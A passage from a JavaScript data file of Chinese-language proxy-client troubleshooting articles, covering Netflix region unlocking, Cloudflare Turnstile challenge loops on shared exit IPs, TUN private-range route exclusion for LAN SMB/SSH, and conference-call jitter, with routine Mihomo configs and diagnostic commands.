        heading: '先分清你用的这个节点到底“解没解锁非自制剧”，一秒无痕验真法',
        paragraphs: [
          '千万别拿《怪奇物语》《鱿鱼游戏》《纸牌屋》这些由 Netflix 自己花钱投资版权属全地球通发的 **Netflix Originals（自制原创剧）** 去检验一条节点到底算不算解锁！绝大多数即使早就被 Netflix 全面拉黑严管的老烂机房 IP，一样照放这些自制剧毫无障碍（给人一种“我解锁成功了”的假象），偏偏一点非自制第三方版权电影立马当场红框报 **`unblocker or proxy`**！',
          '行业内检验当前节点对非自制剧（真正完整地区库）是否具备完整解锁资质的经典快速验证法，是打开隐私无痕浏览器直接请求查看全球公开知名非自制第三方测试片目页（例如经典日剧或全球非自制校验编号如 **`netflix.com/title/80018499`（绝命毒师）** 或 **`70143836`** 能否完整看到正常的片集介绍与播放按钮而不报地区缺失/代理错误——记住如果节点仅仅部分解锁自制剧，打开这种第三方全局代表剧往往压根搜不到或直接隐藏不存在！）',
        ],
      },
      {
        heading: '即便机场节点确认“本来完整解锁”，为什么到你手上一打开依然报检测到代理？',
        paragraphs: [
          '排除了节点自身原因（假设在机场群确认大家都能看），但到自己设备上偏偏弹错？90% 概率正是本地操作和分流配置引发的**“地域并发分裂自爆”**：',
          '**自爆点 1：开着多节点 `load-balance` 负载均衡看视频**——视频主网页是香港-01拿的页面、下一秒高清切片 CDN (`nflxvideo.net`) 或权限验证 (`fast.com` / `nflximg`) 被轮询扔到了香港-05甚至日本-02！流媒体后台一看同一条播放令牌跨了两个完全不同段和机房的 IP 同时发请求，当场锁死判代理！务必对 `GEOSITE,netflix` 固定锁死在**单选 `select` 手动选定的同一节点（或者带较长 `tolerance` 稳定不动的高可用 `url-test` 首选唯一稳点）**；',
          '**自爆点 2：IPv6 双栈地址泄漏或浏览器 Cookie 残存地域污染**——参考 TK-176，一旦你的电脑或 Apple TV 通过家里原生中国宽带 IPv6 直接偷连过一边 Netflix，当场直接踢出报错；同理若你刚才错连过一个未解锁或者被封节点，浏览器记录下的风控 Cookie 还在继续作祟，必须彻底清空 Site Data 或打开全新无痕隐身窗口重登测试！',
        ],
        codeBlock: {
          lang: 'yaml',
          title: 'Mihomo 中防止看流媒体时因为多域分散与负载均衡踢掉解锁的固定单线锁定模板',
          code: `proxy-groups:
  # 严格对流媒体使用手动固定精选组 (select)，绝对禁止对 Netflix/Disney+ 使用 load-balance！
  - name: "🎬 流媒体单线锁定"
    type: select
    proxies:
      - "SG-原生解锁-01"
      - "HK-流媒体解锁-01"

rules:
  - GEOSITE,netflix,🎬 流媒体单线锁定
  - DOMAIN-SUFFIX,nflxvideo.net,🎬 流媒体单线锁定
  - DOMAIN-SUFFIX,nflximg.net,🎬 流媒体单线锁定
  - DOMAIN-SUFFIX,nflxext.com,🎬 流媒体单线锁定
  - GEOSITE,disney,🎬 流媒体单线锁定
  # 同时确保 dns.ipv6: false 且关闭未妥善全站接管的宿主机公网 IPv6 直连防止泄露撞墙！`,
        },
      },
      {
        heading: '理解什么是商业机场普遍采用的“流媒体 DNS 劫持解锁”及其稳定性特征',
        paragraphs: [
          '其实除了少数重金直接采购真正住宅原生 IP (`Native ISP IP`) 的顶级高价线路之外，市面上许多高性价比商业机场能让廉价机房节点看上 Netflix/Disney+，幕后运用的技术叫 **DNS 流媒体流转解锁（内部 SNI 反代解锁）**：即那台香港数据中心机器自己在机柜里用内网 DNS 悄悄把你的 `netflix.com` 解析引向另一台持有干净真原生 IP 的专用解锁落地出口机！这种机制在平时极其划算好用——唯独当你遇到**本地客户端居然开启了强制使用自己的普通加密 DNS 去代替远端节点解析 `netflix.com` 并把拿到的假 IP 直接塞给香港节点连接（例如在没有正确配妥 Fake-IP 远端解析的 `Redir-Host` 模式且漏开了 `override-destination: true` 下把香港节点逼着绕开自己的内部解锁 DNS 直奔官网）**，或者遇到机场后台那台共用的“公用 DNS 解锁中继机”刚好被集体抓包封了新段时，就会瞬间集体短暂失效提示 `unblocker`！',
        ],
      },
    ],
    troubleshooting: {
      symptom: '前天用着 `SG-01` 看 Disney+ 顺滑得很，今天一打开死活卡在圈圈转或者报错区域不可用 83 号错误码 / 检测到代理！',
      diagnosis: [
        '第一时间切到无痕隐身窗口（清掉本地设备可能粘连的旧地区验证 Session）并确认客户端 **`dns.ipv6` 与物理网卡 IPv6** 没有暗中直接逃跑直出；',
        '打开你的机场订阅面板或官方通知渠道核实：若该节点依赖共享 DNS 解锁且恰好遭上游例行清封换 IP 期，往往同一家机场的邻近备用节点（如切到同区另几条备用节点或换去该机场明确标明原生 `Native IP` 专线，参考榜单对如闪跃、环球梯等特色线路评价）通常早已迅速恢复或一直稳如盘石。',
      ],
    },
    riskAndRollback: {
      riskNote: '不要为了到处找免费“看剧解锁方法”而往主力日常上网配置文件里填入来历极其可疑的“全网免费公益解锁 DNS 地址”！任何未经审验的未知远程 DNS 兼 SNI 解锁反代服务器都有极大潜力偷偷截留劫持你在访问其它普通账号时的流甚至替换页面内容！',
      rollbackSteps: [
        '在发现某个常用流媒体节点突然失去解锁报错时，在 `🎬 流媒体单线锁定` 组切换同区域另外一条经过检验标注解锁的备用通道，配合退出重打开一次流媒体 App 刷新当前账户授权状态。',
        '针对家中的 Apple TV / Android TV 等客厅设备，若怀疑设备本身缓存住了错误地域记录或偶发原生 IPv6 偷跑，参考 TK-148 在网关路由器侧彻底把电视盒子锁定为纯 IPv4 走单一流媒体固定出口节点，长期稳固不折腾。',
      ],
    },
    faqs: [
      {
        q: '“我打开某网测试说我的节点 IP 绿标全部解锁 Netflix，但为什么我的客户端连上去看剧集列表明显少了一半热门韩剧美剧？”',
        a: '极其常见的“只看了自制剧 (`Originals`) 假解锁”兼地区版权库差异！第一，许多老旧简陋测速脚本仅测 `netflix.com` 本身通不通或测一部全球通播的自制剧就亮绿灯，而真正**全球非自制剧 (`Full Library`)** 才受严格保护；第二，哪怕真完整解锁，**不同国家的片库完全不同**（比如香港区的《绝命毒师》或美区专属剧集、日本区独有海量新番动漫，如果用错了地区节点就搜索不到对应限定片库！），看剧前先确认下你选的节点所在国家到底有你想看那部剧的当地播放权！',
      },
      {
        q: '“为什么用着 Fake-IP 模式有时候看某些机场的 DNS 解锁节点特别顺，但换去某些手动 Redir-Host 路由却解锁失效了？”',
        a: '极好的原理透视！因为 **`Fake-IP` 模式会把最原本的域名 `www.netflix.com` 直接顺着隧道递交给机场落地服务器自己去解析！** 这恰好完美命中机场服务端机房内部配置好的专属“流媒体 DNS 解锁劫持解析器”拿回人家给你安排好的解锁通道 IP；反过来如果你在自己路由搞了个 `Redir-Host` 模式，你自己在家本地拿着 `1.1.1.1` / `8.8.8.8` 先查出了一串普通标准公共 Netflix IP，然后命令机场节点直连那个标准公共 IP，相当于**直接硬绕过了人家机场后端帮你配置好用于解锁的那台内部专属解锁 DNS！** 想在 Redir-Host 下也保留享受机场后端内置 DNS 解锁，务必确保核心配置没有关闭域名传递或者开启带 `override-destination` 规则由机场远端决定真实目的地。',
      },
    ],
    references: [
      { label: 'Netflix Help Center: Watching TV Shows and Movies via VPN/Proxy Error', url: 'https://help.netflix.com/en/node/277' },
      { label: 'Mihomo Official Proxy-Groups Select Mode Specification', url: 'https://wiki.metacubex.one/config/proxy-groups/select/' },
    ],
    relatedSlugs: [
      'native-ip-vs-broadcast-ip-for-ai-and-streaming',
      'apple-tv-tvos-stash-surge-vs-router-gateway',
      'fake-ip-vs-redir-host-deep-mechanism',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-31',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-237',
    slug: 'openai-cloudflare-challenge-loop-and-turnstile',
    shelf: 'C6',
    title: '访问海外站点无限循环转圈验证？剖析高风险共享落地 IP 触发低信誉评分的缓解做法',
    seoTitle: '梯子IP总是无限人机验证循环怎么办：Cloudflare Turnstile低信誉ip缓解做法',
    seoDescription: '分析连接某便宜机场或热门公共出口节点打开海外技术论坛、文档及OpenAI时不断遭遇Cloudflare Turnstile人机挑战转圈甚至无限循环验证的成因，剖析共享机房ASN信誉分跌破阈值的机理兼实用缓解对策。',
    primaryKeyword: '梯子IP总是无限人机验证循环怎么办',
    searchIntent: '高频痛点 / 人机验证',
    lead: '用机场刷网页最折磨心智的体验莫过于碰上那个标志性的绿色勾勾小方块：**“正在验证您是否是真人……” (`Cloudflare Turnstile / Challenge`)**！平时点一下一秒就放你过去了；偏偏今天选了某个节点以后，那个小圈转了五秒跳出勾打上刚刷新页面，一秒钟后又冷酷无情地弹回“请重新验证您是不是人类”，像陷入了永恒鬼打墙循环里彻底打不开网页正文——其实站点服务器早就认定你背后这个共享出口 IP 正在被人狂刷黑产！',
    principleSummary: '全网半壁江山的站点与大模型前端都站在 **Cloudflare WAF / Turnstile 防线** 背后。它维护着一套实时动态的全球 IP 与 ASN 风险声誉评分账本：当一家超低价百人千人共用的廉价机场把所有人全塞进同一台普通热门数据中心共享 IP 出海（且里面混着跑高频自动化脚本爬虫、暴力撞库机器或者恶意扫描肉鸡）时，该 IP 在几小时之内信誉分就会惨遭清零跌进黑名单池——站点直接拉满最高难度防御拦截甚至拒绝向高危评分段发放通行 Cookie！最根本稳妥的缓解手法在于**避开过度拥挤的高风险热门节点、切换冷门低负载原生或高信誉专线落地、并同步治理本地浏览器指纹与 Cookie 一致性**。',
    sections: [
      {
        heading: '理解为什么明明“点了真人校验通过”，却一跳转就再把你踢回重验？',
        paragraphs: [
          '当你在浏览器完成点击通过验证那一秒，Cloudflare 往你当前浏览器里种下了一枚名为 **`cf_clearance`** 的通行证 Cookie。正常人接下来五分钟内顺畅浏览无需再点；然而遭遇以下三重破坏条件之一时，这枚刚刚生成的通行证立刻当场变废纸作废、迫使网页永无止境原地重开新验证：',
          '**条件 1（极端严重的 IP 信誉赤字）**：该节点所在共享服务器 IP 刚刚正在遭受全网恶意泛洪滥用，WAF 直接下了死命令“不管你点过几次，只要从这个超黑名单 IP 进来且稍微带任何一丁点可疑指纹信号一律强制拦截反复复核甚至直接 1020/403 拒绝”；',
          '**条件 2（出口 IP 与验证时刻发生分裂）**：如果你开着多节点随机均衡 (`load-balance`) 或者刚通过某条专线拿到 `cf_clearance`，结果加载页面的下一步资源或者重刷请求跳去了另一个节点 IP——**`cf_clearance` 是严密绑定验证那一瞬的客户端 IP 与 `User-Agent` 的！IP 一换一秒作废，立刻死循环验证！**',
          '**条件 3（浏览器指纹反常或时区语言极其冲突）**：参考 TK-188，使用了乱七八糟“抗指纹防追踪魔改插件”故意返回了彻底崩溃的 Canvas/TimeZone 数据、甚至强行屏蔽了必需的本地存储 Cookie/LocalStorage 导致 `cf_clearance` 压根没存住！',
        ],
      },
      {
        heading: '五步实操有效缓解并大幅降频逃离人机验证循环指南',
        paragraphs: [
          '千万别傻傻站在同一个网页对着那个无限转圈按钮机械连点二十遍（你点得越凶，后台风控越觉得你在试图用打码机器人暴力撞破防线！）。按下列清单快速操作即可迅速逃离鬼打墙：',
        ],
        bullets: [
          '**第 1 步（立竿见影首选）：立即切换到同一家机场里面人少冷门的独立落地地区节点（或高信誉专线标注如原生 IP / 家宽 / 冷门小国节点）**！哪怕同在一家机场，“HK-01 / US-01”往往是全员默认第一排挤破头的重灾污染区，往列表后面挑几个排名靠后的节点或者冷门区域（如台湾、日本冷门节点、甚至欧洲合规冷门小节点）信誉度常常高得不可思议，一次秒过再也不弹窗！',
          '**第 2 步：严禁在 `url-test` 短间隔乱跳策略组甚至 `load-balance` 组中浏览任何高频带验证站点**（死守单一固定手动 `select` 节点维持 `cf_clearance` 一致有效）。',
          '**第 3 步：检查浏览器状态——千万别在开着全阻断第三方 Cookie、全清储存脚本的极其苛刻隐私模式下刷验证站**（`cf_clearance` 本身依赖常规有效站点 Cookie 兼正常工作 JS 验证环境），临时关闭过度激进的反指纹骚操作扩展验证对比。',
          '**第 4 步：从终端彻底排查是否开启了导致请求头畸形的第三方软件或过期 HTTP/2 缓存**，清一遍该网站对应的站内残留过期 Cookie 后用纯净无痕模式重新请求一次。',
        ],
        codeBlock: {
          lang: 'bash',
          title: '在终端侧排查某节点出口 IP 在目标站点面前是否已遭硬拒或被 Cloudflare 拦截测试命令',
          code: `# 用 curl 检查当前所选端口节点访问目标站点时返回的 HTTP 状态码与 CF 响应头 (排查 cf-mitigated)：
curl -sI -x http://127.0.0.1:7890 https://chatgpt.com/ | grep -i -E "HTTP/|cf-ray|cf-mitigated|server"

# 判读关键指标：
# - 若出现 "cf-mitigated: challenge" 且换好几条常规主页依然如此，说明该单一节点出口 IP 已被高危风控标红；
# - 立刻在面板切换不同机房节点或原生标注节点重跑一次对比，直到恢复干净的常规响应！`,
        },
      },
      {
        heading: '长期治本工程选择：高洁净质量专线 vs 独立静态干净落地',
        paragraphs: [
          '客观说清楚机场分级之间的天然护城河：几十块钱全年不限量的超低价大杂烩共享小机场，必然充斥着成百上千台自动化脚本狂刷接口，它们的全区共享节点几乎天天深陷无限验证循环里无法正常流畅干活；**而像榜单前列注重运维管控、单用户隔离与严禁高危滥用（封杀恶意爬虫兼按需提供较干净原生/低并发线路，如环球梯、闪跃等主力稳线）的服务商，日常正常浏览网页弹验证的几率会断崖式大幅缩水**。如果工作高度依赖 100% 全天候零验证流畅处理重资产海外站点，参考 TK-085 配合一台月付极低价格的冷门独立纯净落地 VPS 挂到专线后面充当私人专属唯一出口，从此彻底与全网其他人共享污染绝缘！',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我明明已经换到一个号称极度干净的原生住宅 IP（甚至是我自己独享的美国静态 IP），怎么在某一个浏览器窗口打开站点依然还是无限循环验证！',
      diagnosis: [
        '优先排查 **两件事**：① **看下电脑/浏览器自身是不是由于系统本地 `hosts` 残留、或者某浏览器扩展（例如某些广告屏蔽规则误拦截了 Cloudflare 验证域 `challenges.cloudflare.com` 加载脚本！）** 导致验证沙盒根本没跑完校验流程一直被卡死原地重刷！关闭部分极端脚本插件并确保 `challenges.cloudflare.com` 放行畅通；',
        '② **彻底清除那个站点已经发黑坏掉的本机本地 Cookie 兼检查当前系统时间准确度**（若本地系统时间偏离实际标准时间太远，同样导致时间窗口核验不过关！），紧接着重启一个干净无插件 Chrome Profile 再访问即可恢复一次性通过。',
      ],
    },
    riskAndRollback: {
      riskNote: '网上某些不法开发者或者地下插件宣称提供“能全自动偷偷帮你绕开或者静默暴力破解刷过 Cloudflare Turnstile/CAPTCHA 的魔改破解插件工具”——绝对严厉禁止使用！这类来路不明破解脚本不仅 100% 违背各类平台合规安全底线极易引发账号瞬间封号停用，本身还极其容易藏有恶毒盗取你所有网站 Cookie 和密码表单的隐藏后门！',
      rollbackSteps: [
        '遇到任何节点触发持续无限验证循环时，礼貌停止连续刷请求以免进一步加深该节点的风险评分，冷静切换至同机场内信誉更干净的冷门备用线路或按需求升级高洁净独立通道。',
        '保留一个不装任何乱七八糟注入扩展的纯粹官方原版独立 Chrome 配置文件专门用于正常打开高要求 AI 与开发者站点，消除因为奇葩插件破坏验证流程引发的人造鬼打墙。',
      ],
    },
    faqs: [
      {
        q: '“为什么有时候我明明选的是机场里面非常贵的香港专线节点，看网页竟然还比美国冷门节点更容易弹 Cloudflare 人机验证？”',
        a: '因为**“连接延迟低/专线快”和“这个出口 IP 上面有几千个人同时在干什么”是完全不同的两个维度！** 大多数商业机场为了照顾 80% 用户的日常默认体验，几乎全员首选且默认自动化策略全部疯狂拥挤挤在排头那几个香港/新加坡高速入口对应落地上（流量密度极高、鱼龙混杂最易被全网扫出高风险共享行为）；相反，机场后台列表末尾那些延迟多出几十毫秒、大家平时根本懒得点的日本冷门分流机或美国合规独立机因为并发访问人数稀疏、没有恶意爬虫乱刷，信誉评分反而像处子之地一样干净健康！',
      },
      {
        q: '“同样是看 `cf-mitigated`，我在同一台电脑开代理软件去连谷歌完全正常，怎么连上一些冷门开发论坛或资料博客反而天天死磕人机验证？”',
        a: '因为各家站长对防御级别的安全阈值设置不一样！谷歌拥有全球顶级的自有账号风险感知；而许多中小技术站点和资料博客站长自己懒得调微精细防御参数，一遇到小规模垃圾爬虫光临就直接去 Cloudflare 控制台把整体安全等级拉成 **`I am under attack` 或对全量数据中心 ASN 一刀切弹出交互挑战**，使得凡是从任何已知云厂商机房出口访问的人全部受到无差别盘查，属于正常站点防御策略差异。',
      },
    ],
    references: [
      { label: 'Cloudflare Turnstile & WAF Bot Management Overview', url: 'https://developers.cloudflare.com/turnstile/' },
      { label: 'Mihomo Official Select & URL-Test Stability Best Practices', url: 'https://wiki.metacubex.one/config/proxy-groups/' },
    ],
    relatedSlugs: [
      'timezone-locale-and-browser-fingerprint-hygiene',
      'native-ip-vs-broadcast-ip-for-ai-and-streaming',
      'custom-dialer-proxy-chaining-landing-ip',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-31',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-238',
    slug: 'clash-tun-breaks-local-smb-and-ssh-to-lan',
    shelf: 'C6',
    title: '开启 TUN 全局模式后访问局域网 NAS SMB 共享或 SSH 连内网虚拟机极慢或中断？私网段排除修复',
    seoTitle: '开启Clash TUN后访问内网NAS SMB变慢：route-exclude-address私网绕过修复',
    seoDescription: '解决在Windows/macOS开启Clash/sing-box TUN虚拟网卡模式后挂载本地NAS SMB网络驱动器传输大文件速度暴跌或中途掉线、SSH连同局域网测试机断连的高发排障，深入剖析流量误入用户态再由DIRECT返转造成的剧烈损耗及完整私网段排除写法。',
    primaryKeyword: '开启Clash TUN后访问内网NAS SMB变慢',
    searchIntent: '局域网排障 / TUN',
    lead: '刚把电脑换成功能强大的 **TUN 虚拟网卡模式**，打开谷歌确实飞快——可紧接着准备打开桌面映射的家里千兆 NAS 共享文件夹（SMB `\\192.168.10.50`）传几张高清原图，或者用终端 SSH 连进旁边架着的树莓派跟虚拟机调试代码时，不仅速度从跑满内网 `110 MB/s` 暴跌成可怜的十几兆甚至彻底断连超时！把代理软件关掉一秒又跑满千兆！很多人还以为这辈子不能兼得本地高速 SMB 与 TUN 代理了。',
    principleSummary: '发生内网传输雪崩的根源在于**“即使规则写了 `GEOIP,PRIVATE,DIRECT`，但包照样先被吸进用户态代理进程肚子里空转了一整圈”**！如果你没有把内网私有 IP 段列入更加彻底底层的 **`tun.route-exclude-address`（系统路由层彻底绕开 TUN，压根不准经过代理软件！）**，你往旁边那台仅隔一根网线的 NAS 传送的几十 GB 视频，也要先被系统硬塞进虚拟 TUN 字符网卡，翻进用户态 Go 语言的 TCP/IP 协议栈拆解重组、查完一遍巨型规则表确认命中 `DIRECT`、再极其狼狈地吐回物理网卡发给 NAS——不仅平白多耗几倍的上下文拷贝 CPU，稍微遇上大吞吐或者部分内核用户态缓存波动直接就把要求极稳时延的 SMB / SSH 长连接给搞断了！',
    sections: [
      {
        heading: '透彻分辨 `rules: PRIVATE,DIRECT` 与 `tun.route-exclude-address` 的层级鸿沟',
        paragraphs: [
          '这是几乎 90% 刚接触写配置文件的人都曾混淆过的核心边界：**在 `rules:` 底下写的那句 `IP-CIDR,192.168.0.0/16,DIRECT` 只是“软件内部的分流判决（到了代理程序手心里面之后决定直接放直出）”，它根本挡不住数据包已经被操作系统路由表拉进 `Meta / sing-tun` 虚拟网卡这一物理现实！**',
          '而写在 `tun:` 模块下面的 **`route-exclude-address`**（在 sing-box 则是 `tun` 入站里的 **`route_exclude_address`**），直接作用于操作系统底层的路由表注入阶段：核心启动构建 TUN 路由表时，明确通知 Windows/macOS/Linux 内核——“去往 `192.168.0.0/16`、`10.0.0.0/8`、`172.16.0.0/12` 这些地盘的所有数据包，直接走原本极速的物理网卡交换机直发，连看都不要看 TUN 虚拟网卡一眼！” 这一下内网 SMB 和局域网 SSH 才真正恢复 0 毫秒延迟兼千兆/万兆全线速狂飙！',
        ],
      },
      {
        heading: '完整覆盖 RFC 1918 + RFC 6598 的 TUN 内网硬排除标配配置兼路由表检查',
        paragraphs: [
          '除了常规大家记得住的三段常见私有地址，强烈建议一并顺手加全 RFC 6598 运营商级/Tailscale 专用 CGNAT 地址段（`100.64.0.0/10`）、以及链路本地与多播段（防止和前面的本地发现及打印机冲突，参考 TK-190），下面提供一份可以直接粘贴至 Mihomo 兼对照终端检验是否真实剔除成功的实用模板。',
        ],
        codeBlock: {
          lang: 'yaml',
          title: 'Mihomo TUN 硬排除全部私网段消除内网 SMB/SSH 损耗的标准配置与路由查验',
          code: `tun:
  enable: true
  stack: system
  auto-route: true
  # 核心防护：从操作系统路由层彻底豁免一切局域网与Cgnat私网段，零消耗物理直通交换机！
  route-exclude-address:
    - 10.0.0.0/8          # RFC 1918 A类私网段（涵盖常见工作室/公司内网）
    - 100.64.0.0/10       # RFC 6598 运营商级 NAT 及 Tailscale / ZeroTier 常用段
    - 169.254.0.0/16      # Link-Local 链路本地地址段
    - 172.16.0.0/12       # RFC 1918 B类私网段（涵盖 Docker 默认桥与企业内网）
    - 192.168.0.0/16      # RFC 1918 C类私网段（家庭路由器/NAS SMB 主力网段）
    - 224.0.0.0/4         # 组播地址段

# 验证排除是否真的生效（Windows PowerShell / Linux/macOS 检验去往你 NAS IP 如 192.168.10.50 的实际接口）：
# Windows: Find-NetRoute -RemoteIPAddress 192.168.10.50  (接口索引不应指向 Meta TUN!)
# macOS:   route -n get 192.168.10.50 | grep interface  (应返回物理 en0/en1，而非 utunX!)`,
        },
      },
      {
        heading: '额外加分细节：排查是不是同时开了 `strict-route: true` 或者通过“内网域名”访问导致 DNS 绕行',
        paragraphs: [
          '如果写完这排硬核 `route-exclude-address`，直接输 NAS 数字 IP `\\192.168.10.50` 确实飞快跑到满速千兆了，但换成输入你给 NAS 起的局域网名字（例如 `\\MY-NAS` 或者 `nas.home.arpa`）偏偏又慢下来甚至连不上？**那问题就纯粹退回到了“名称解析没有排除 Fake-IP”上面！** 回看 TK-151 与 TK-170，确保局域网设备名和 `.lan` / `.local` / `.home.arpa` 通通在 `fake-ip-filter` 清单里放行返回真实局域网 IP（绝不返回 `198.18.x.x` Fake-IP 让包误钻进 TUN！），内外才能完全融为一体！',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我配置进了 `route-exclude-address` 全套私网，可重启代理打开路由表一查、或者在测试机 SSH/SMB 依然感觉数据流走进了代理进程甚至连接报掉线！',
      diagnosis: [
        '优先排查 **两项极高发原因**：① **查看你的代理软件 GUI 主界面里是不是单独勾选了一个名叫“严格路由 (Strict Route)”或者在自己覆写脚本里面被某条硬模板给强制删掉了 `route-exclude-address`！**（部分早年客户端版本在处理带 `strict-route: true` 时如果内部未精准合并用户自定义的 `route-exclude-address` 列表，可能会生成两条盖过默认子网的超大高优先路由导致内网段被吞进去）；',
        '② **注意核对你的内网主机使用的是不是 `IPv6` 私有链路/ULA 地址（如 `fe80::` / `fd00::`）连的 SMB**！部分操作系统在挂载本地 NAS 名字时如果同时拿到本地 IPv6 地址，而你的代理恰恰又开着未排除局域网 IPv6 段的双栈 TUN 拦截，就会出现“IPv4 排除了却被 IPv6 拽进 TUN 拖慢掉线”的漏网奇观！一并加入 `fc00::/7` 与 `fe80::/10` 即可彻底绝杀。',
      ],
    },
    riskAndRollback: {
      riskNote: '不要图省事去把一个你并不太清楚归属的外部大型公网地址段或者误写错误的子网掩码丢进 `route-exclude-address` 里面（否则不仅那个公网目标彻底丢失代理、而且还留下一张混乱不清的系统路由表导致将来多网切换冲突）。',
      rollbackSteps: [
        '如果是在某个正在紧急拷几十 G 大文件或者跑长时间内网数据库同步，临时又没时间重新排错清理路由表时，最稳干脆操作：**暂停切出 TUN 模式五分钟（改用普通只代理网页的系统 HTTP 代理模式）**，内网物理线速即刻丝滑跑满不受一丝拖累！',
        '随时用上面代码里的 `Find-NetRoute` / `route -n get <NAS_IP>` 一行命令验证确认局域网设备下一跳接口明确落回到真实物理网卡上。',
      ],
    },
    faqs: [
      {
        q: '“我电脑用的 `sing-box` 配置文件，上面这个 `route-exclude-address` 写法在 sing-box 里该写在哪儿、字段名叫啥？”',
        a: '在 `sing-box` 1.10+ 的 `inbounds` → `"type": "tun"` 里面，对应配置字段名用下划线叫做 **`"route_exclude_address"`**（注意在新版 `sing-box 1.11+` 中还进一步允许直接写精简无比的 **`"route_exclude_address_set": ["geoip-private"]`** 来通过二进制集一键豁免私有及保留地址段！），或者把那六七行精准私网段数组填进 `"route_exclude_address"` 即可完全达到同等零折损效果。',
      },
      {
        q: '“如果是连接自己在局域网同屋子里那台 Linux 虚拟机或者 WSL2，开启 `gVisor` TUN 栈还是 `system` TUN 栈对内网性能影响更大？”',
        a: '一旦你正确写妥 **`route-exclude-address`** 把内网全段全部从系统路由层直接劈出去跳过 TUN，不管你后面的代理 TUN 用 `gVisor` 还是 `system`，**所有局域网内网流量压根连 TUN 虚拟网卡的边都不沾，全走操作系统自己原生网卡驱动！** 哪怕万兆内网 SMB 传输一样轻松拉满，丝毫不受用户态协议栈的半分拖累！',
      },
    ],
    references: [
      { label: 'Mihomo Official TUN Inbound & route-exclude-address Docs', url: 'https://wiki.metacubex.one/config/inbound/tun/' },
      { label: 'sing-box Official TUN Inbound & route_exclude_address Reference', url: 'https://sing-box.sagernet.org/configuration/inbound/tun/' },
    ],
    relatedSlugs: [
      'mdns-and-netbios-local-discovery-through-tun',
      'tun-stack-system-vs-gvisor-vs-mixed-selection',
      'home-lab-reverse-proxy-and-bypass-local-domains',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-36',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-239',
    slug: 'zoom-slack-teams-split-audio-packet-loss-fix',
    shelf: 'C6',
    title: '跨国线上会议语音断断续续？单独为语音端口启用非丢包优化节点并关闭激进 Mux',
    seoTitle: '开梯子打Zoom Teams语音断断续续优化：Jitter低抖动选线与关Mux指南',
    seoDescription: '彻底解救远程办公人士在Zoom、Slack Huddles、Microsoft Teams与Google Meet开英文视频会时声音像机器人咔咔卡顿或者断音延迟的难题，解释实时语音核心需求是低抖动(Jitter <15ms)兼可靠UDP而非单线程测速高带宽，提供分流低负载专线加关Mux调优方案。',
    primaryKeyword: '开梯子打Zoom Teams语音断断续续优化',
    searchIntent: '办公排障 / 语音通话',
    lead: '用测速网页随便都能拉出两三百兆下行带宽的高端大流量梯子，平常看 YouTube 4K 流畅无比，可偏偏一开跨国远程项目周会——**Microsoft Teams、Zoom 或者 Slack Huddles 里同事说话的声音突然开始一截一截断续像机器人电音、共享屏幕延迟慢半拍甚至动不动“Network unstable”！** 为什么看超清大片都没问题，区区每秒几十 KB 音频流却频频出洋相？',
    principleSummary: '高清视频看重的是允许有十几秒缓冲垫底的**大平均吞吐量**（半路偶尔丢一个包花一秒重传补回来，你完全感觉不到！）；而**双向实时语音与视频会议（Zoom / Teams / Meet / Slack Huddles）对缓冲几乎零容忍——它们只要极其微小的带宽（几十 Kbps–2Mbps），却以极其残酷的标准死磕“全天候极低网络抖动 (`Jitter < 15ms`) 与 0% 瞬间突发丢包”！** 一旦节点正在经过高丢包公网路由、错开了会导致队头阻塞的激进多路复用 `Multiplex`（或者禁掉了 UDP 强逼实时媒体包走重传滞后 TCP），会议语音瞬间卡成电音！',
    sections: [
      {
        heading: '理解为什么“大带宽视频好节点”常常反而是“语音会议灾难地雷”',
        paragraphs: [
          '看片用户最爱选什么节点？通常喜欢选机场里标着 `0.2x` 超低倍率的超大流量廉价普通直连下载节点（甚至带高并发暴力超发协议）——这些下载节点上面挤满了正在狂下几百 GB 大文件的重度用户，整个机器端口和海缆队列经常充斥着几十上百毫秒的突发缓冲膨胀波峰（Jitter 忽高忽低从 40ms 跳到 300ms！）。看视频靠着长达 30 秒缓存毫不察觉，而实时会议软件只要超过 150ms 没收到下一个语音数据包，为了跟上实时说话进度直接当作**“丢包吞音处理”**，你的耳朵里听到的就是咔嚓咔嚓残缺断续电音！',
          '同时务必警惕：**如果在自己配置或者客户端里手痒打开了“单连接 TCP 多路复用 (`Mux / smux`)”或者用了禁掉了原生 `udp: true` 转发的通道去连 Zoom/Teams/Slack**：前者会在遇到哪怕 1% 微小丢包时整条链路一起冻结停摆，后者更是逼迫本来走轻量不重传 UDP `3478/8801/443` 的媒体流硬走沉重排队 TCP 通道引发声音滞后拖尾一两秒钟！',
        ],
      },
      {
        heading: '实时跨国语音优化标准落地方案：独立 `🎙️ 语音低抖动` 策略组 + `MTR StDev` 实测检出',
        paragraphs: [
          '为每天开会的海外通讯工具建立一条脱离平时下载狂飙流量的“洁净贵宾专线通道”：把 Zoom、Slack、Teams、Google Meet 的核心进程与媒体关联域明确剥离出来指派到机场名单里**明确走 `IEPL/IPLC` 物理专线、负载极低（往往是 `1x` 甚至更高品质常规核心专线）、原生支持完整 UDP Relay 且延迟标准差 `StDev` 极小**的节点，兼确保电脑这边千万别开冲突的 Mux。',
        ],
        codeBlock: {
          lang: 'bash',
          title: '用 MTR 检测出“低延迟低抖动 (StDev < 5ms)”最稳会议专属入口及规则配置思路',
          code: `# 1. 在终端连续采样 100 发包对比候补机场入口的真实抖动标准差 (重点盯最后一行 StDev 与 Loss%！)：
# sudo mtr -rwzc 100 -T -P 443 entry-a.airport.example

# 2. Mihomo 配置中单独划分纯正低抖动语音专线分组（并绝不混用 Mux 或禁用 UDP 的节点）：
# rules:
#   - PROCESS-NAME,zoom.us,🎙️ IPLC低抖动会议专线
#   - PROCESS-NAME,Slack.exe,🎙️ IPLC低抖动会议专线
#   - DOMAIN-SUFFIX,zoom.us,🎙️ IPLC低抖动会议专线
#   - DOMAIN-SUFFIX,slack.com,🎙️ IPLC低抖动会议专线
#   - DOMAIN-SUFFIX,teams.microsoft.com,🎙️ IPLC低抖动会议专线`,
        },
      },
      {
